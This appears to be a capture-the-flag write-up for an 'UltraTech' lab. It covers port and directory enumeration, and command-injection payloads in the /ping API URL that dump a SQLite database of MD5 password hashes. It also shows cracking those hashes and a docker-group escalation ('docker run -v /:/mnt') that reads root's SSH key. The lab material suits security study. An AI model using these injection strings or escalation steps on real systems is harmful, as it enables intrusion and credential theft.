# UltraTech 

## Task 1
CTF assignment: <br/>
You have been contracted by UltraTech to pentest their infrastructure. 
It is a grey-box kind of assessment, the only information you have 
is the company's name (UltraTech) and their server's IP address (10.66.154.141).<br/>

Deploye Lab Machine and AttackBox. 


## Task 2: It's enumeration time! 

#### Q: Which software is using the port 8081?
A: Node.js

How I got there: 
```bash
nmap -sC -sV -p- 10.66.154.141

Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-11-27 22:01 UTC
Nmap scan report for ip-10-66-154-141.ec2.internal (10.66.154.141)
Host is up (0.00031s latency).
Not shown: 65531 closed tcp ports (reset)
PORT      STATE SERVICE VERSION
21/tcp    open  ftp     vsftpd 3.0.5
22/tcp    open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 79:0d:3a:c2:d2:0c:6f:83:7c:a4:3d:f8:d4:65:b7:e6 (RSA)
|   256 83:9e:91:c9:67:50:1c:f5:63:41:44:8a:23:f1:c9:aa (ECDSA)
|_  256 15:14:e6:15:63:cb:72:dc:13:80:e3:6f:90:3d:73:5f (ED25519)
8081/tcp  open  http    Node.js Express framework
|_http-cors: HEAD GET POST PUT DELETE PATCH
|_http-title: Site doesn't have a title (text/html; charset=utf-8).
31331/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-server-header: Apache/2.4.41 (Ubuntu)
|_http-title: UltraTech - The best of technology (AI, FinTech, Big Data)
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 16.21 seconds
```

#### Q: Which other non-standard port is used?
A: 31331 

#### Q: Which software using this port?
A: Apache 

#### Q: Which GNU/Linux distribution seems to be used?
A: Ubuntu

#### Q: The software using the port 8081 is a REST api, how many of its routes are used by the web application?
A: a

How I got there: 

Fetched the web app on port 31331:  
```bash
curl -s http://10.66.154.141:31331
```
The HTML source code revealed a JS reference at the bottom of the page to js/app.min.js. Tried removing the ".min" and the un-minified version of the .js script was also available and easer to read. Here I piped the beautified version of app.js into less, so it's easier to page up and down through the code in Terminal:   
```bash
curl -s http://10.66.154.141:31331/js/app.js | less 
#searched for /api/ by typing "api/"+ Enter while .js open in less - found no results 
```
Opened http://10.66.154.141:31331/js/ in Firefox on AttackBox and found 3 .js files: 
```bash
api.js
app.js
app.min.js 
```
Pulled up http://10.66.154.141:31331/js/api.js, which revealed 2 endpoints: 
```javascript
//...
function getAPIURL() {
	return `${window.location.hostname}:8081`
}
//...
function checkAPIStatus() {
	const req = new XMLHttpRequest();
	try {
	    const url = `http://${getAPIURL()}/ping?ip=${window.location.hostname}`
	    req.open('GET', url, true); 
        //...
    }
}            
//..
form.action = http://${getAPIURL()}/auth //
```
<br />

## Task 3: Let the fun begin

#### Q: There is a database lying around, what is its filename?
A: utech.db.sqlite 

Via Firefox url bar, entered the the param to /ping endpoint and got the following response
```bash
http://10.66.150.253:8081/ping?ip=127.0.0.1 

PING 127.0.0.1 (127.0.0.1) 56(84) bytes of data. 64 bytes from 127.0.0.1: icmp_seq=1 ttl=64 time=0.050 ms --- 127.0.0.1 ping statistics --- 1 packets transmitted, 1 received, 0% packet loss, time 0ms rtt min/avg/max/mdev = 0.050/0.050/0.050/0.000 ms 
```

URL query string can be manually manipulated. Tried appending a pipe character to see if Command Injection works and got the following: 
```bash 
#entered these variations in Firefox browser's url bar: 
http://10.66.150.253:8081/ping?ip=127.0.0.1|`ls`
http://10.66.150.253:8081/ping?ip=127.0.0.1%27\n%27`ls`
http://10.66.150.253:8081/ping?ip=10.66.150.253%27;%27`ls` 

#Firefox browser displayed the name of the .sqlite db: 
ping: utech.db.sqlite: Name or service not known  
```


#### Q: What is the first user's password hash?
A: f357a0c52799563c7c7b76c1e7543a32

```bash 
#tried using Linux cat command to read the contents of the .sqlite file via command injection: 
http://10.66.150.253:8081/ping?ip=10.66.150.253';'`cat%20utech.db.sqlite` 
http://10.66.150.253:8081/ping?ip=10.66.150.253%27;%27`cat%20utech.db.sqlite` 

#Firefox browser displayed the name of the .sqlite db: 
ping: ) ���(Mr00tf357a0c52799563c7c7b76c1e7543a32)Madmin0d0ea5111e3c1def594c1684e3b9be84: Name or service not known   
```



#### Q: What is the password associated with this hash?
A: n100906

```bash 
user: r00t  #not quite root
hash: f357a0c52799563c7c7b76c1e7543a32 
cracked hash: n100906

user: admin 
hash: 0d0ea5111e3c1def594c1684e3b9be84 
cracked hash: mrsheafy
```
Ran the above question's result for the first user through CrackStation.com. It turned out to be an MD5 hash: <br />
<img src="images/task3_q_hashpw.png" width="800"><br/>

<img src="images/task4_admin_user.png" width="800"><br/>



## Task 3: the root of all evil!  

#### Q: What are the first 9 characters of the root user's private SSH key??
A: MIIEo****


More scanning with dirb to find hidden directoryies   
```bash 
dirb http://10.66.150.253:31331

-----------------
DIRB v2.22    
By The Dark Raver
-----------------

START_TIME: Sat Nov 28 01:51:43 2026
URL_BASE: http://10.66.150.253:31331/
WORDLIST_FILES: /usr/share/dirb/wordlists/common.txt

-----------------

GENERATED WORDS: 4612                                                          

---- Scanning URL: http://10.66.150.253:31331/ ----
==> DIRECTORY: http://10.66.150.253:31331/css/                                            
+ http://10.66.150.253:31331/favicon.ico (CODE:200|SIZE:15086)                            
==> DIRECTORY: http://10.66.150.253:31331/images/                                         
+ http://10.66.150.253:31331/index.html (CODE:200|SIZE:6092)                              
==> DIRECTORY: http://10.66.150.253:31331/javascript/                                     
==> DIRECTORY: http://10.66.150.253:31331/js/                                             
+ http://10.66.150.253:31331/robots.txt (CODE:200|SIZE:53)                                
+ http://10.66.150.253:31331/server-status (CODE:403|SIZE:281)                            
                                                                                          
---- Entering directory: http://10.66.150.253:31331/css/ ----
(!) WARNING: Directory IS LISTABLE. No need to scan it.                        
    (Use mode '-w' if you want to scan it anyway)
                                                                                          
---- Entering directory: http://10.66.150.253:31331/images/ ----
(!) WARNING: Directory IS LISTABLE. No need to scan it.                        
    (Use mode '-w' if you want to scan it anyway)
                                                                                          
---- Entering directory: http://10.66.150.253:31331/javascript/ ----
==> DIRECTORY: http://10.66.150.253:31331/javascript/jquery/                              
                                                                                          
---- Entering directory: http://10.66.150.253:31331/js/ ----
(!) WARNING: Directory IS LISTABLE. No need to scan it.                        
    (Use mode '-w' if you want to scan it anyway)
                                                                                          
---- Entering directory: http://10.66.150.253:31331/javascript/jquery/ ----
+ http://10.66.150.253:31331/javascript/jquery/jquery (CODE:200|SIZE:271756)              
                                                                                          
-----------------
END_TIME: Sat Nov 28 01:51:51 2026
DOWNLOADED: 13836 - FOUND: 5

```

More enumeration with gobuster:
```bash 
gobuster dir -u http://10.66.175.168:31331 -w /usr/share/dirb/wordlists/common.txt

===============================================================
Gobuster v3.6
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://10.66.175.168:31331
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/dirb/wordlists/common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.6
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
/.htaccess            (Status: 403) [Size: 281]
/.htpasswd            (Status: 403) [Size: 281]
/.hta                 (Status: 403) [Size: 281]
/css                  (Status: 301) [Size: 321] [--> http://10.66.175.168:31331/css/]
/favicon.ico          (Status: 200) [Size: 15086]
/images               (Status: 301) [Size: 324] [--> http://10.66.175.168:31331/images/]
/index.html           (Status: 200) [Size: 6092]
/javascript           (Status: 301) [Size: 328] [--> http://10.66.175.168:31331/javascript/]
/js                   (Status: 301) [Size: 320] [--> http://10.66.175.168:31331/js/]
/robots.txt           (Status: 200) [Size: 53]
/server-status        (Status: 403) [Size: 281]
Progress: 4614 / 4615 (99.98%)
===============================================================
Finished
===============================================================
```

Took a look at the robots.txt file, found /utech_sitemap.txt: 
```bash 
curl -s http://10.66.175.168:31331/robots.txt
Allow: *
User-Agent: *
Sitemap: /utech_sitemap.txt

#robots.txt reveals utech_sitemap.txt: 
curl -s http://10.66.175.168:31331/utech_sitemap.txt
/
/index.html
/what.html
/partners.html
```

Opened the above pages in Firefox and found an unlisted login page here:  
http://10.66.175.168:31331/partners.html <br />

Tested credentials for "r00t" and "admin" users (found earlier) and they worked.<br />
<img src="images/task4_partners_login.png" width="800"/><br />

found a note left by admin user for r00t user: <br />
<img src="images/task4_auth_msg.png" width="800"/><br />

SSH'd into the server as r00t and took a look around - turns out the r00t user is part of the docker user group: 
```bash
ssh r00t@10.65.180.146 
#... 
r00t@ip-10-65-180-146:~$ whoami
r00t
r00t@ip-10-65-180-146:~$ id
uid=1001(r00t) gid=1001(r00t) groups=1001(r00t),116(docker)
r00t@ip-10-65-180-146:~$ docker images
REPOSITORY   TAG       IMAGE ID       CREATED       SIZE
bash         latest    495d6437fc1e   7 years ago   15.8MB

r00t@ip-10-65-180-146:~$ docker run -v /:/mnt -it bash
bash-5.0# whoami
root
bash-5.0# ls -la
total 64
drwxr-xr-x    1 root     root          4096 Nov 28 21:43 .
drwxr-xr-x    1 root     root          4096 Nov 28 21:43 ..
-rwxr-xr-x    1 root     root             0 Nov 28 21:43 .dockerenv
drwxr-xr-x    1 root     root          4096 Mar 20  2019 bin
drwxr-xr-x    5 root     root           360 Nov 28 21:43 dev
drwxr-xr-x    1 root     root          4096 Nov 28 21:43 etc
drwxr-xr-x    2 root     root          4096 Mar  4  2019 home
#...
drwxr-xr-x   23 root     root          4096 Nov 28 21:33 mnt
#...
bash-5.0# cd mnt/root/
bash-5.0# ls -la  
total 60
drwx------   10 root     root          4096 Oct 26  2025 .
drwxr-xr-x   23 root     root          4096 Nov 28 21:33 ..
-rw-------    1 root     root          1136 Oct 26  2025 .bash_history
-rw-r--r--    1 root     root          3303 Oct 26  2025 .bashrc
drwx------    2 root     root          4096 Mar 22  2019 .cache
drwx------    3 root     root          4096 Oct 26  2025 .config
drwx------    3 root     root          4096 Mar 22  2019 .emacs.d
drwx------    3 root     root          4096 Mar 22  2019 .gnupg
drwxr-xr-x    5 root     root          4096 Oct 26  2025 .npm
drwxr-xr-x    8 root     root          4096 Oct 26  2025 .nvm
-rw-r--r--    1 root     root           161 Jan  2  2024 .profile
-rw-------    1 root     root             0 Mar 22  2019 .python_history
drwx------    2 root     root          4096 Oct 26  2025 .ssh
#...
bash-5.0# cd .ssh
#...
bash-5.0# cat id_rsa 
#... 
MIIEo**** 
```


















